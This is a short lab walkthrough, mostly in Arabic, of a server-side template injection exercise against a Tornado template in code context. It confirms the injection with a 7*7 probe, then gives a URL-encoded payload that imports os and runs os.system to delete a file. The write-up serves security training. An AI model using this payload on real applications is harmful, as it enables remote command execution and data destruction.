# Basic server-side template injection (code context)

## 1. Lab overview

تُستخدم قيمة `blog-post-author-display` داخل تعبير قالب Tornado. يمكن الخروج من التعبير وإدراج تعليمات Python.

## 2. Objective

استغلال قالب Tornado لحذف الملف `/home/carlos/morale.txt`.

## 3. Walkthrough

يغيّر الطلب `POST /my-account/change-blog-post-author-display` قيمة الاسم الظاهر فوق التعليق.

![السياق القابل للتحكم](img/1.png)

اختبر `user.name}}{{7*7}}`؛ ظهور `49` بعد الاسم يثبت وجود الحقن في code context.

![تأكيد SSTI](img/2.png)

استخدم كتلة `{% import os %}` مع `os.system` لحذف ملف Carlos ثم أعد تحميل التعليق.

![تنفيذ Python](img/3.png)

Use the following lab-specific payload in the indicated parameter or template:

```text
blog-post-author-display=user.name}}{%25+import+os+%}{{os.system('rm%20/home/carlos/morale.txt')}
```
